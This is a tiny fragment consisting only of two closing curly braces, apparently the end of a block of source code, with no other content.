    }
}
